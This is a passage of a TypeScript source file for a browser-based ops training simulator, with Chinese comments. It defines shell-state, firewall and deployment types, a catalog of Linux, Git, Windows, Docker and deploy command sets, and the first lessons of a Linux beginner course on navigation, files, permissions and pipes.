/* ═══════════════════════════════════════════════════════════════
   OPS CENTER — Platform Command Engine
   Multi-platform ops training: Linux, Git, Windows, Docker
   ═══════════════════════════════════════════════════════════════ */

import {
  type FsNode, type LinuxUser, type LinuxGroup, type MountEntry,
  buildInitialTree, resolvePath, dirname, basename,
  getNode, getParentNode, setNode, deleteNode, makeDir, makeDirs, makeFile, makeSymlink, copyNode,
  canWrite, access, probe, probeParentWritable, canRemoveFrom,
  listDir, formatLsLong, formatLsShort, formatLsDate, formatSize,
  findFiles, grepFile, grepRecursive,
  modeToString, parseMode, pathToDisplay,
  getProcessList, formatProcessTable, formatTopOutput,
  getProcContent,
  DEFAULT_USERS, DEFAULT_GROUPS, DEFAULT_MOUNTS, DEFAULT_ENV, TEACHING_PASSWORD,
  buildUsbTree,
} from "./linux-fs";

// ─── Core Types ──────────────────────────────────────────────

export type PlatformId = "linux" | "git" | "windows" | "docker" | "deploy";
export type TrainingMode = "quest" | "sandbox";

export type ShellLine = {
  text: string;
  /**
   * error = 这条命令失败了（判定关卡完成时要排除）；
   * alert = 命令成功了，只是输出内容本身像错误（grep 到的 error 日志、合并冲突提示），照样红字显示，但不代表敲错命令
   */
  tone?: "normal" | "success" | "error" | "warn" | "info" | "alert";
  /** 有值时表示这是一条「输入回显」行，会先渲染提示符再渲染命令 */
  prompt?: string;
};

/* ─── Linux 防火墙 ────────────────────────────────────────────
   真机上内核里只有一张表（netfilter，用 iptables 操作），ufw 和 firewalld 都只是它的
   门面：ufw 把一条 allow 同时写进内核和 /etc/ufw；firewalld 则是「运行时区 + 永久区」
   两套配置，不写 --permanent 的规则 reload 就没了。
   所以这里只存一份规则表，每条规则自己记清楚：谁加的、现在生效吗、重启后还在吗。
   最值钱的知识点就在这 —— `ufw status` 干干净净，`iptables -L` 里却可能躺着一条 DROP。 */

export type FirewallRule = {
  /** 端口，如 "22"；纯来源规则留空串 */
  port: string;
  proto: "tcp" | "udp" | "any";
  action: "ALLOW" | "DENY";
  /** 来源：Anywhere / 192.168.1.0/24 / 203.0.113.7 */
  from: string;
  /** 谁加的：iptables -L 能看到全部，ufw status 只认自己那份，firewall-cmd 认 firewalld 那份 */
  origin: "ufw" | "firewalld" | "iptables";
  /** 现在在内核里生效 */
  runtime: boolean;
  /** 已经写进永久配置（重启 / reload 后还在） */
  permanent: boolean;
  /** firewalld 用服务名加的规则（--add-service=http），--list-all 里显示服务名而不是端口 */
  service?: string;
};

export type FirewallState = {
  /** 总开关：ufw status 的 active/inactive、firewall-cmd --state 的 running/not running */
  enabled: boolean;
  /** 默认入站策略：deny 时 iptables INPUT 链的策略就是 DROP */
  defaultIncoming: "allow" | "deny";
  /** 默认出站策略（ufw default allow outgoing），决定 OUTPUT 链的策略 */
  defaultOutgoing: "allow" | "deny";
  rules: FirewallRule[];
};

/** 本机监听端口（ss 读它）—— 每台机器的世界不一样，所以跟着关卡种子走 */
export type ListenerEntry = {
  proto: "tcp" | "udp";
  bind: string;
  port: number;
  process: string;
  pid: number;
  fd: number;
};

/* ─── 部署实战：这台机器上发布的应用 ────────────────────────────
   真机上「服务在不在跑」是内核里的事实（进程 + 监听端口），不是配置文件说了算。
   所以这里也把状态放在一处：谁在监听哪个端口、进程号多少、日志写在哪。
   应用怎么起、听哪个端口，则老老实实从它自己的配置文件里读（application.yml 的
   server.port、.env 里的 PORT）—— 改了配置重启，端口真的会变。 */

export type DeployApp = {
  /** systemd unit 名 / pm2 应用名 */
  unit: string;
  /** 代码和产物所在目录 */
  dir: string;
  /** 用什么守护：systemd / pm2 / docker */
  kind: "systemd" | "pm2" | "docker";
  /** 启动命令（提示里给学生看的原样那一条） */
  start: string;
  /** 哪门语言写的 —— 起不来的时候各家框架的原话不一样，报错要报对 */
  lang?: "java" | "node" | "python" | "go";
  /** node 应用具体是哪个框架：启动横幅长得不一样（Next 那个 ▲ 不是 Nitro 的） */
  framework?: "next" | "nuxt" | "vite";
  /** 监听端口写在哪份配置文件里（相对 dir） */
  configFile?: string;
  /** unit 里 EnvironmentFile 指向的文件（少了它进程起来就崩，这就是事故关的根因之一） */
  envFile?: string;
  /** 缺了就不启动的环境变量名 */
  env?: string[];
  /** 健康检查路径，如 /actuator/health */
  health?: string;
  /** 健康检查返回的原文 */
  healthBody?: string;
  /** 除了健康检查，这个应用还认哪些路由（"/" 就是首页） */
  routes?: string[];
  /** 现在听的端口（启动时按 configFile 解析出来；没跑就是 undefined） */
  port?: number;
  pid?: number;
  status: "Running" | "Stopped" | "Failed";
  /** 日志文件（journalctl -u 读它） */
  logFile?: string;
  /** systemd 认不认识这个单元（写了 unit 文件还得 daemon-reload 才算数） */
  loaded?: boolean;
};

/** nginx 站点：完全由配置文件内容解析而来，模型不另存一份「我以为的配置」 */
export type DeploySite = {
  /** 配置来自哪份文件（报错时要指出文件名） */
  file: string;
  listen: number;
  serverName: string;
  /** 静态站点的根目录 */
  root?: string;
  /** try_files 最后一个参数（SPA 的 /index.html 就靠它） */
  tryFiles?: string;
  /** 反代的上游：127.0.0.1:8080 */
  proxyPass?: { host: string; port: number };
  /** location 前缀（/ 或 /admin/） */
  location: string;
  /** 该 location 的 alias 目录（子目录部署用） */
  alias?: string;
};

/* ─── Linux 分页器：less / more ────────────────────────────────
   真机里 less/more 一旦打开就接管键盘：空格翻页、/ 搜索、q 退出，全程不用回车，
   也不是「敲一条命令」—— 所以它走不了 executeLinux 那条路。这里给它一份独立的会话
   状态，键盘由界面调 pagerKey() / pagerSearch() 送进来，和 vim 的 :wq 是一个路子：
   引擎负责「世界的样子」，界面只负责把按键送进来。 */

/** 一次分页器会话（less/more 打开着） */
export type PagerSession = {
  cmd: "less" | "more";
  /** 打开的文件（绝对路径） */
  path: string;
  /** 打开那一刻读进来的全部行；权限只在这时校验一次 */
  lines: string[];
  /** 当前屏第一行的下标 */
  top: number;
  /** 最近一次 /搜索 的词 */
  query?: string;
  /** 命中的行号 */
  hits: number[];
  /** 现在停在 h.hits[hitIndex] 这一处 */
  hitIndex: number;
};

/** 分页器「做过什么」的账本：会话结束后仍然留着，判题查的就是它 */
export type PagerLog = {
  opened?: string;
  cmd?: "less" | "more";
  /** 空格 / f / z / PgDn 翻过几屏 */
  pagedDown?: number;
  /** b / PgUp 回翻过几屏 */
  pagedUp?: number;
  /** 按过 G 跳到末尾 */
  jumpedEnd?: boolean;
  /** 按过 g 回到开头 */
  jumpedTop?: boolean;
  /** 搜索过的词（按先后） */
  searched?: string[];
  /** 按过几次 n 跳到下一处命中 */
  nextMatch?: number;
  /** 按过 q 退出 */
  exited?: boolean;
  /** 这个分页器不认识的键（more 里的 k / g / G 之类）：按了没反应，但账上记着 */
  ignored?: string[];
};

export type ShellState = {
  platform: PlatformId;
  cwd: string;
  user: string;
  files: Record<string, string>; // used by git, windows, docker
  staged: string[];
  commits: { hash: string; message: string; branch: string; files?: string[] }[];
  branches: Record<string, string | null>;
  branch: string;
  remote: string | null;
  images: Record<string, { tag: string; size: string }>;
  containers: Record<string, { image: string; status: "running" | "stopped"; ports?: string; restart?: string; mounts?: string[]; networks?: string[]; env?: string[]; /** 真机 ps 第一列的 12 位十六进制 */ id?: string }>;
  services: Record<string, "Running" | "Stopped">;
  volumes: string[];
  networks: string[];
  modified: string[];
  // Git-specific
  /** git config 里的键值（git config --list 读它） */
  gitConfig?: Record<string, string>;
  /** 子模块：路径 → 锁定的提交 */
  submodules?: Record<string, string>;
  /** 标签：标签名 → 说明（空串代表轻量标签） */
  tags?: Record<string, string>;
  /** 工作树：目录 → 所在分支（含主工作树） */
  worktrees?: Record<string, string>;
  /** bisect 二分查找的进度 */
  bisect?: { phase: "need-bad" | "need-good" | "searching"; remaining: number; candidate: string } | null;
  /**
   * 合并/变基撞了冲突：教学模拟里冲突只发生在「两边改了同一个文件」。
   * resolved 是「学生已经把文件改好并 git add 过」—— 状态机：冲突 → 解决 → 收尾（commit / rebase --continue）。
   */
  conflict?: { kind: "merge" | "rebase"; file: string; theirs: string; resolved?: boolean } | null;
  // Docker-specific
  /** compose 起的服务栈（docker compose up / ps / down 读它） */
  compose?: { project: string; services: { service: string; container: string; image: string; ports: string }[] } | null;
  // Linux-specific
  linuxFs?: FsNode;
  users?: Record<string, LinuxUser>;
  groups?: Record<string, LinuxGroup>;
  currentUser?: string;
  originalUser?: string;
  /** su 的会话栈：exit 时逐层退回上一个用户 */
  suStack?: string[];
  /** 等密码的挂起动作（su 需要输密码，sudo 不需要） */
  pendingAuth?: { kind: "su"; target: string; login: boolean; tries?: number } | null;
  /** vim 打开的绝对路径，:wq 保存时用 */
  vimTarget?: string;
  /** vim 插入模式里敲进来的内容（按行累积），:wq 时真实写进文件 */
  vimBuffer?: string;
  /**
   * 打开这个 vim 会话时用的身份（`sudo vim /etc/fstab` 就是 root）。
   * 真机上 sudo 给的是「整个 vim 进程」的权限，所以 :wq 保存时还是那个身份 ——
   * 不记住它的话，sudo vim 打开的文件保存时会被当成普通用户，报 E212 写不进去。
   */
  vimUser?: string;
  /**
   * 这次 vim 会话编辑的是什么：普通文件，还是 crontab 的计划表。
   * `crontab -e` 打开的也是 vim（真机如此），但 :wq 时的行为完全不同 ——
   * 计划表要先校验 5 个时间字段，写盘也要按「目标用户」的身份走（crontab 是 setgid 程序，
   * 普通用户照样能改自己的计划表），所以必须区分开。
   */
  vimKind?: "file" | "crontab";
  /** crontab 会话的目标用户（`sudo crontab -e -u student` 里的 student） */
  crontabUser?: string;
  /** 打开着的分页器会话（less / more） */
  pagerSession?: PagerSession;
  /** 分页器操作账本（退出后仍留着，判题查它） */
  pagerLog?: PagerLog;
  mounts?: Record<string, MountEntry>;
  /** 设备自己的数据（卸载后保留，重新挂载还能看到） */
  devices?: Record<string, FsNode>;
  /** 防火墙规则表（ufw / firewalld / iptables 三个门面共用这一份内核状态） */
  firewall?: FirewallState;
  /** ss / netstat 打印的监听表 */
  listeners?: ListenerEntry[];
  env?: Record<string, string>;
  prevCwd?: string;
  exitCode?: number;
  // Deploy-specific（部署实战平台：一台 Linux 机器 + 上面发布的应用）
  /** 这台机器上要发布的应用：怎么起、听哪个口、健康检查打哪儿 */
  deployApps?: Record<string, DeployApp>;
  /** nginx 站点：从配置文件真解析出来的（listen / root / proxy_pass / try_files） */
  deploySites?: DeploySite[];
  /** nginx -t 最近一次的结果：配置文件改坏了以后 reload 也应该失败 */
  deployNginxTest?: { ok: boolean; at?: string } | null;
};

export type CommandResult = {
  lines: ShellLine[];
  effect: string;
  focus: string;
  action: string;
  state: ShellState;
};

export type ChallengeStep = {
  id: string;
  title: string;
  /** 这一步要做什么：一句祈使句说清楚目标，不写具体语法（语法在 hint 里） */
  prompt: string;
  /** 完成标志：跑完以后终端里应该能看到什么，用来判断自己是否做对了 */
  check?: string;
  hint: string;
  command: string;
  action: string;
  /**
   * 「看结果」判定：不关心学生用什么命令写出来的，只看执行完之后世界变成什么样了。
   * 命令匹配（command 字段）照旧先判 —— 两种判定满足其一就算完成。
   */
  outcome?: StepOutcome;
  /**
   * 用 vim 改配置的步骤：这一行内容需要在插入模式里敲进去（hint 里也会原样提示学生）。
   * 显式写出来是为了让自动回放脚本能把整个 vim 编辑过程重演一遍，验证「敲完 :wq 结果真的对」。
   */
  vimAppend?: string;
  /**
   * 用 vim 改「文件里已有的那一行」：要在 vim 里敲的替换命令（如 `:%s/port: 8081/port: 8080/`）。
   * 插入模式只能往后追加，改存量内容只能靠 :s —— 落地部署里改配置全是这一下，
   * 同样显式写出来，回放脚本才能把「替换 + :wq」重演一遍。
   */
  vimSubstitute?: string;
  /**
   * 分页器步骤：打开 less/more 之后要按的原始按键（" " = 空格 / "j" / "G" / "q" …）。
   * 以 / 开头的写法表示「按 / 输入后面的词再回车」（如 "/ERROR" 就是一次搜索）。
   * 快捷键不是「敲一条命令」，全靠界面把按键送进引擎 —— 显式写出来是为了让回放脚本
   * 能把整段操作重演一遍，验证「按完这些键结果真的对」。
   */
  pagerKeys?: string[];
  /**
   * 故意让学生跑一条「会报错」的命令（排错类关卡里要亲眼看 Permission denied / bad day-of-week
   * 长什么样）。只影响自检脚本 —— check-seeds 默认把「参考命令报错」当成问题，标了这个才放过；
   * 判题照旧只看 outcome（报错 + 结果断言都满足照样过关）。
   */
  expectError?: boolean;
};

/** 结果判定的 DSL：对执行完的 ShellState 断言「某个东西现在应该是什么样」 */
export type StepOutcome =
  | { kind: "file"; path: string; contains?: string }   // 文件存在；contains 还要求内容里包含这段字
  | { kind: "file-gone"; path: string }                  // 文件/目录不存在了
  | { kind: "dir"; path: string }                        // 目录存在
  | { kind: "same"; src: string; dst: string }           // 两份文件内容一致（备份类任务）
  | { kind: "perm"; path: string; mode: string }         // 权限位，如 "-rw-r--r--" / "drwxr-xr-x"
  | { kind: "owner"; path: string; user: string }        // 所有者是某个用户（chown）
  | { kind: "symlink"; path: string; target: string }    // 软链接存在且指向 target
  | { kind: "cwd"; path: string }                        // 当前所在目录（cd 类任务）
  | { kind: "user"; name: string }                       // 当前身份（su / exit 类任务）
  | { kind: "mounted"; path: string; device?: string }   // 某个挂载点挂上了（mount 类任务）
  | { kind: "output";                                     // 这条命令打印了什么（查看 / 搜索类任务）
      contains?: string | string[];                       // 输出里出现这些内容（数组 = 全都要出现）
      notContains?: string | string[];                    // 输出里不能出现这些内容（确认已经删干净）
      exact?: boolean;                                    // true = 要求「某一行正好等于」而不是「包含」
      lines?: number;                                     // 输出正好多少行（head -n 3 这类「只看前几行」）
    }
  | { kind: "service"; name: string; status: "Running" | "Stopped" }  // 服务最终状态（不管怎么改的）
  | { kind: "env"; key: string; value?: string }         // 环境变量存在；给了 value 还得值也对
      | { kind: "pager";                                     // 分页器操作（less / more 的快捷键）
          cmd?: "less" | "more";
          opened?: string;                                   // 按路径尾段匹配
          pagedDown?: number;                                // 至少往下翻过 N 屏（空格 / f / z / PgDn）
          pagedUp?: number;                                  // 至少往回翻过 N 屏（b / PgUp）
          jumpedEnd?: boolean;                               // 按过 G
          jumpedTop?: boolean;                               // 按过 g
          searched?: string;                                 // /搜索 过这个词
          nextMatch?: number;                                // 按过 N 次 n
          exited?: boolean;                                  // 按过 q
          ignored?: string;                                  // 按过一个这台分页器不认的键（more 里的 k/g/G）
        }
  | FirewallOutcome                                       // 防火墙规则表（ufw / firewalld / iptables 都算）
  | { kind: "http";                                        // 发一个请求：看它到底返回来什么
      path: string;                                        // 请求路径，如 "/" / "/api/orders" / "/actuator/health"
      port?: number;                                       // 打到哪个端口（默认 80，也就是走 nginx）
      status?: number;                                     // 期望的状态码（502 / 404 / 200）
      contains?: string[];                                 // 响应体里要有这些字
    }
  | { kind: "listener"; port: number; process?: string }   // 有进程在这个端口上监听（ss -lntp 看得到）
  | { kind: "port-free"; port: number }                    // 这个端口上没人在听了（清掉占坑的进程）
  | CrontabOutcome                                         // 定时任务计划表（crontab -l 看到的那份文件）
  | { kind: "all"; of: StepOutcome[] };                  // 上面这些全都要满足

export type ChallengeLevel = {
  id: number;
  title: string;
  subtitle: string;
  difficulty: 1 | 2 | 3 | 4 | 5;
  icon: string;
  steps: ChallengeStep[];
};

// ─── Platform Catalog ────────────────────────────────────────

export const platformCatalog: Record<PlatformId, {
  name: string;
  shortName: string;
  icon: string;
  accent: string;
  description: string;
  prompt: string;
  commands: string[];
}> = {
  linux: {
    name: "Linux 运维",
    shortName: "Linux",
    icon: "◉",
    accent: "cyan",
    description: "66 关完整路线：从终端基础到真实生产事故总指挥，外加关键配置文件的逐字段精读、短参数专项和 less/more 快捷键打磨",
    prompt: "student@ops-lab:~$",
    commands: ["pwd", "whoami", "id", "hostname", "ls -la", "ls -lh", "cd", "cat", "head -n", "tail -f", "grep", "grep -c", "find", "cp", "mv", "mkdir -p", "touch", "rm", "rm -f", "ln -s", "chmod", "chown", "echo", "less", "more", "vim", "tar -zcvf", "tar -tzf", "ps aux", "top", "df -h", "du -sh", "free -h", "uname -a", "hostnamectl", "lscpu", "lsblk", "ip addr", "ss -tulnp", "ufw", "iptables -L -n", "iptables-save", "firewall-cmd", "systemctl", "crontab -e", "mount", "umount", "sudo", "su", "exit", "env", "export", "source", "wc -l", "wc -c", "sort", "history", "clear", "help"],
  },
  git: {
    name: "Git 版本控制",
    shortName: "Git",
    icon: "⑂",
    accent: "amber",
    description: "32 关完整路线：从第一次提交到冲突解决专项，再到终极工作流考核",
    prompt: "git@ops-lab:~/project$",
    commands: ["git init", "git status", "git add .", "git commit -m", "git diff", "git log --graph", "git show", "git branch", "git switch", "git merge", "git stash", "git tag", "git reset", "git revert", "git remote add", "git push", "git pull", "git fetch", "git rebase", "git cherry-pick", "git blame", "git reflog", "git config", "git bisect", "git clone"],
  },
  windows: {
    name: "Windows 运维",
    shortName: "Windows",
    icon: "⊞",
    accent: "blue",
    description: "30 关完整路线：从 PowerShell 基础到终极系统排障",
    prompt: "PS C:\\OpsLab\\Training>",
    commands: ["Get-Location", "Get-ChildItem", "Set-Location", "New-Item", "Copy-Item", "Move-Item", "Remove-Item", "Get-Content", "Set-Content", "Select-String", "Get-Process", "Get-Service", "Start-Service", "Stop-Service", "Restart-Service", "Test-Connection", "Get-NetIPConfiguration", "Get-NetTCPConnection", "Get-ComputerInfo", "Get-Volume", "Get-HotFix", "Get-ScheduledTask", "Get-EventLog", "Get-WinEvent", "Compress-Archive", "Expand-Archive", "Get-NetFirewallRule", "Get-LocalUser", "Get-Disk", "Get-Counter", "$env:PATH", "ping", "tracert", "nslookup", "ipconfig", "systeminfo", "tasklist", "sfc /scannow"],
  },
  docker: {
    name: "Docker 容器",
    shortName: "Docker",
    icon: "▣",
    accent: "violet",
    description: "30 关完整路线：从镜像基础到终极微服务部署",
    prompt: "docker@ops-lab:~$",
    commands: ["docker --version", "docker info", "docker pull", "docker images", "docker build -t", "docker run -d", "docker ps", "docker ps -a", "docker logs", "docker exec", "docker inspect", "docker stop", "docker start", "docker restart", "docker rm", "docker rmi", "docker volume create", "docker volume ls", "docker network ls", "docker network create", "docker network inspect", "docker system df", "docker system prune", "docker container prune", "docker stats", "docker top", "docker cp", "docker compose up", "docker compose down", "docker compose ps", "docker tag", "docker push", "docker save", "docker load", "docker swarm init", "docker service create"],
  },
  deploy: {
    name: "部署实战",
    shortName: "Deploy",
    icon: "⇧",
    accent: "green",
    description: "9 关部署实战：Spring Boot / Spring Cloud / FastAPI / Go / React / Vue / Nuxt / Next 各一关，最后一关是发布事故现场排查",
    prompt: "deploy@ops-lab:~$",
    // 沙盒快捷键只显示不带空格的短命令（SandboxSidebar 会先过滤掉带空格的），
    // 所以单命令排前面，长命令留在后面给 Tab 补全和速查手册用
    commands: ["ls", "cat", "tail", "grep", "ss", "curl", "systemctl", "journalctl", "nginx", "pm2", "mvn", "npm", "pnpm", "go", "java", "uvicorn", "python3", "docker", "sudo", "su", "chmod", "chown", "ln -s", "which", "kill", "tar -zxvf", "unzip", "ss -lntp", "curl -I", "curl -s", "journalctl -u", "nginx -t", "nginx -s reload", "systemctl status", "systemctl restart", "systemctl daemon-reload", "systemctl enable", "pm2 start", "pm2 list", "pm2 logs", "pm2 save", "mvn package", "mvn clean package", "mvn -DskipTests package", "npm ci", "npm run build", "pnpm install", "pnpm build", "go build", "java -jar", "python3 -m venv", "pip install -r", "docker build -t", "docker run -d", "docker ps", "tail -f"],
  },
};

// ─── Challenge Levels: Linux (30) ────────────────────────────

const linuxLevels: ChallengeLevel[] = [
  // ── Phase 1: 基础入门 (1-8) ──
  { id: 1, title: "你好，终端", subtitle: "服务器没有鼠标，所有操作靠命令。先学会「定位自己」和「说话」。", difficulty: 1, icon: "⌁", steps: [
    { id: "pwd", title: "我在哪？", prompt: "先确认自己站在哪个目录里。", check: "终端回一行 /home/student", hint: "pwd", command: "pwd", action: "pwd", outcome: {"kind":"output","contains":"/home/student","exact":true} },
    { id: "whoami", title: "我是谁？", prompt: "确认现在用的是哪个账号，后面很多命令都受身份影响。", check: "终端回一行 student", hint: "whoami", command: "whoami", action: "whoami", outcome: {"kind":"output","contains":"student","exact":true} },
    { id: "echo", title: "让终端说话", prompt: "让终端把一段文字原样打印出来，先熟悉输入命令再看输出这个循环。", check: "终端回一行 Hello", hint: "echo Hello", command: "echo Hello", action: "echo", outcome: {"kind":"output","contains":"Hello","exact":true} },
  ]},
  { id: 2, title: "探索目录", subtitle: "Linux 的文件系统是一棵倒置的树，/ 是根。学会「看」和「走」是所有操作的基础。", difficulty: 1, icon: "⌂", steps: [
    { id: "ls", title: "看看家里有什么", prompt: "看当前目录里有什么（默认不显示隐藏文件）。", check: "列出 desktop/ documents/ downloads/ projects/ 四个目录", hint: "ls", command: "ls", action: "ls", outcome: {"kind":"output","contains":["desktop/","documents/","downloads/","projects/"]} },
    { id: "ls-a", title: "显示隐藏文件", prompt: "看全部内容，包括以点开头的隐藏文件。", check: "多出 .bashrc / .bash_profile / .profile / .bash_logout / .gitconfig", hint: "ls -a", command: "ls -a", action: "ls", outcome: {"kind":"output","contains":[".bashrc",".gitconfig"]} },
    { id: "cd-doc", title: "进入 documents 目录", prompt: "进到 documents 目录里。", check: "命令静默无输出（真机 cd 也不打印）；再跑 pwd 显示 /home/student/documents", hint: "cd documents", command: "cd documents", action: "cd", outcome: {"kind":"cwd","path":"documents"} },
    { id: "pwd-check", title: "确认当前位置", prompt: "确认已经站在 documents 里。", check: "终端回一行 /home/student/documents", hint: "pwd", command: "pwd", action: "pwd", outcome: {"kind":"output","contains":"/home/student/documents","exact":true} },
    { id: "cd-home", title: "回到家目录", prompt: "回到自己的家目录（~ 就是 /home/student）。", check: "命令静默；pwd 又回到 /home/student", hint: "cd ~", command: "cd ~", action: "cd" },
  ]},
  { id: 3, title: "创建与删除", subtitle: "运维工作中，你需要创建临时文件、目录结构，清理过期数据。⚠️ rm 删除后无法恢复！" , difficulty: 2, icon: "＋", steps: [
    { id: "mkdir", title: "创建目录", prompt: "创建一个目录 lab，当这关的练习场地。", check: "命令静默；ls 能看到 lab/", hint: "mkdir lab", command: "mkdir lab", action: "mkdir", outcome: {"kind":"dir","path":"lab"} },
    { id: "touch", title: "创建空文件", prompt: "在 lab 里新建一个空文件 test.txt（touch 只创建或更新时间戳，不写内容）。", check: "命令静默；ls lab/ 能看到 test.txt", hint: "touch lab/test.txt", command: "touch lab/test.txt", action: "touch", outcome: {"kind":"file","path":"lab/test.txt"} },
    { id: "ls-verify", title: "确认创建成功", prompt: "确认文件真的建出来了。", check: "终端回一行 test.txt", hint: "ls lab/", command: "ls lab/", action: "ls", outcome: {"kind":"output","contains":"test.txt"} },
    { id: "rm", title: "删除文件", prompt: "删掉 lab/ 目录下的 test.txt（本关第二步 touch 出来的那个），把目录收拾干净。", check: "命令静默；ls lab/ 里已经没有 test.txt", hint: "rm lab/test.txt", command: "rm lab/test.txt", action: "rm", outcome: {"kind":"file-gone","path":"lab/test.txt"} },
  ]},
  { id: 4, title: "复制与移动", subtitle: "配置文件改坏了怎么办？先备份！cp 复制，mv 移动/重命名。", difficulty: 2, icon: "⇄", steps: [
    { id: "cp", title: "备份文件", prompt: "把 documents/ 里的 hello.txt 复制一份到 desktop/，原件留在原地。", check: "命令静默；ls desktop/ 里出现 hello.txt，documents/hello.txt 还在", hint: "cp documents/hello.txt desktop/", command: "cp documents/hello.txt desktop/", action: "cp", outcome: { kind: "same" as const, src: "documents/hello.txt", dst: "desktop/hello.txt" } },
    { id: "mv", title: "移动文件", prompt: "把 desktop 里那份移回 documents（移动后原位置就没了）。", check: "命令静默；ls desktop/ 里不再有 hello.txt", hint: "mv desktop/hello.txt documents/", command: "mv desktop/hello.txt documents/", action: "mv", outcome: { kind: "all" as const, of: [{ kind: "file-gone", path: "desktop/hello.txt" }, { kind: "file", path: "documents/hello.txt" }] } },
    { id: "mv-rename", title: "重命名文件", prompt: "mv 的另一个用途：改名。把 documents/hello.txt 改名成 documents/greeting.txt。", check: "命令静默；ls documents/ 里现在是 greeting.txt", hint: "mv documents/hello.txt documents/greeting.txt", command: "mv documents/hello.txt documents/greeting.txt", action: "mv-rename", outcome: { kind: "all" as const, of: [{ kind: "file-gone", path: "documents/hello.txt" }, { kind: "file", path: "documents/greeting.txt" }] } },
  ]},
  { id: 5, title: "查看文件内容", subtitle: "服务器出问题了，第一件事是看日志。cat 看全部，head 看开头，tail 看末尾。", difficulty: 2, icon: "▤", steps: [
    { id: "cat", title: "查看完整文件", prompt: "家目录的 documents/ 里有一份学习笔记 notes.txt。用 cat 把它的全部内容打出来。", check: "打印出 Ops Onboarding Notes 和 8 条学习清单，最后一行是 Progress: in progress...", hint: "cat documents/notes.txt", command: "cat documents/notes.txt", action: "cat", outcome: {"kind":"output","contains":["Ops Onboarding Notes","Progress: in progress"]} },
    { id: "head", title: "只看前几行", prompt: "还是 documents/notes.txt：文件太长时用 head 只看开头，取前 3 行。", check: "只打印 3 行：Ops Onboarding Notes、空行、1. Filesystem: everything is a file", hint: "head -n 3 documents/notes.txt", command: "head -n 3 documents/notes.txt", action: "head", outcome: {"kind":"output","lines":3,"contains":["Ops Onboarding Notes","1. Filesystem"]} },
    { id: "tail", title: "看最后几行", prompt: "看日志要看结尾：取 /var/log/syslog 的最后 3 行。", check: "打印最后 3 行，最后一行是 eth0: link up, speed 1000 Mb/s", hint: "tail -n 3 /var/log/syslog", command: "tail -n 3 /var/log/syslog", action: "tail", outcome: {"kind":"output","lines":3,"contains":"eth0: link up"} },
  ]},
  { id: 6, title: "搜索文件内容", subtitle: "日志有几万行，错误藏在里面？grep 是你的搜索引擎。find 在磁盘上找文件。", difficulty: 3, icon: "⌕", steps: [
    { id: "grep", title: "搜索关键字", prompt: "认证日志在 /var/log/auth.log。用 grep 搜关键字 Accepted，找出成功登录的记录。", check: "只命中 1 行 sshd 的 Accepted publickey for student", hint: "grep Accepted /var/log/auth.log", command: "grep Accepted /var/log/auth.log", action: "grep", outcome: {"kind":"output","lines":1,"contains":"Accepted publickey"} },
    { id: "grep-i", title: "忽略大小写搜索", prompt: "nginx 的错误日志在 /var/log/nginx/error.log。用 grep -i 搜 error（-i 忽略大小写）。", check: "命中 2 行 [error]：一行 connect() failed，一行 open() failed", hint: "grep -i error /var/log/nginx/error.log", command: "grep -i error /var/log/nginx/error.log", action: "grep", outcome: {"kind":"output","lines":2,"contains":"[error]"} },
    { id: "find", title: "在磁盘上找文件", prompt: "从根目录开始按文件名找 game.sh。", check: "找到 /home/student/downloads/game.sh；顺带打印 find: '/root': Permission denied（无权限目录被跳过，不是报错）", hint: "find / -name game.sh", command: "find / -name game.sh", action: "find", outcome: {"kind":"output","contains":"/home/student/downloads/game.sh"} },
  ]},
  { id: 7, title: "文件权限", subtitle: "Linux 是多用户系统，权限控制谁能读、谁能写、谁能执行。这是安全的第一道防线。", difficulty: 3, icon: "◇", steps: [
    { id: "ls-l", title: "查看权限详情", prompt: "用长格式看权限位、所有者和大小。", check: "每行开头是 drwxr-xr-x，所有者与所属组都是 student", hint: "ls -l", command: "ls -l", action: "ls-long", outcome: {"kind":"output","contains":["drwxr-xr-x","documents/"]} },
    { id: "chmod-x", title: "添加执行权限", prompt: "downloads/ 里有个游戏脚本 game.sh。用 chmod +x 给它加上可执行权限。", check: "命令静默；ls -l 里 game.sh 变成 -rwxr-xr-x", hint: "chmod +x downloads/game.sh", command: "chmod +x downloads/game.sh", action: "chmod", outcome: { kind: "perm" as const, path: "downloads/game.sh", mode: "-rwxr-xr-x" } },
    { id: "chmod-num", title: "用数字设置权限", prompt: "还是 downloads/game.sh：改用数字法 chmod 644，把权限设成 rw-r--r--。", check: "命令静默；ls -l 里 game.sh 变成 -rw-r--r--", hint: "chmod 644 downloads/game.sh", command: "chmod 644 downloads/game.sh", action: "chmod", outcome: { kind: "perm" as const, path: "downloads/game.sh", mode: "-rw-r--r--" } },
  ]},
  { id: 8, title: "管道与重定向", subtitle: "管道 | 把多个命令串起来，重定向 > 把输出存到文件。这是 Linux 的核心哲学：小工具组合做大事。", difficulty: 4, icon: "⇉", steps: [
    { id: "pipe", title: "管道组合命令", prompt: "用管道把 /var/log/nginx/error.log 的内容交给 grep error，一条命令只看关键行。", check: "打印 2 行 [error]，和单独 grep 的结果一样", hint: "cat /var/log/nginx/error.log | grep error", command: "cat /var/log/nginx/error.log | grep error", action: "pipe-grep", outcome: {"kind":"output","lines":2,"contains":"[error]"} },
    { id: "redirect", title: "输出重定向到文件", prompt: "在 /var/log/nginx/error.log 里 grep error，结果用 > 覆盖写进家目录的 errors.txt。", check: "命令静默；ls 能看到 errors.txt，cat 它就是那 2 行", hint: "grep error /var/log/nginx/error.log > errors.txt", command: "grep error /var/log/nginx/error.log > errors.txt", action: "redirect", outcome: { kind: "file" as const, path: "errors.txt", contains: "error" } },
    { id: "append", title: "追加内容到文件", prompt: "用 >> 把 lesson-8-done 追加到家目录 documents/notes.txt 的末尾，原内容不丢。", check: "命令静默；tail -n 1 documents/notes.txt 能看到 lesson-8-done", hint: "echo lesson-8-done >> documents/notes.txt", command: "echo lesson-8-done >> documents/notes.txt", action: "append", outcome: { kind: "file" as const, path: "documents/notes.txt", contains: "lesson-8-done" } },
  ]},
  { id: 9, title: "高效操作", subtitle: "熟练的运维工程师用一半的按键完成同样的工作。掌握 -p、cd -、ln -s 这些效率工具。", difficulty: 3, icon: "⚡", steps: [
    { id: "mkdir-p", title: "递归创建目录", prompt: "一次把多级目录建出来：projects/src/utils。", check: "命令静默；ls -R projects 能看到三层都建好了", hint: "mkdir -p projects/src/utils", command: "mkdir -p projects/src/utils", action: "mkdir", outcome: { kind: "dir" as const, path: "projects/src/utils" } },
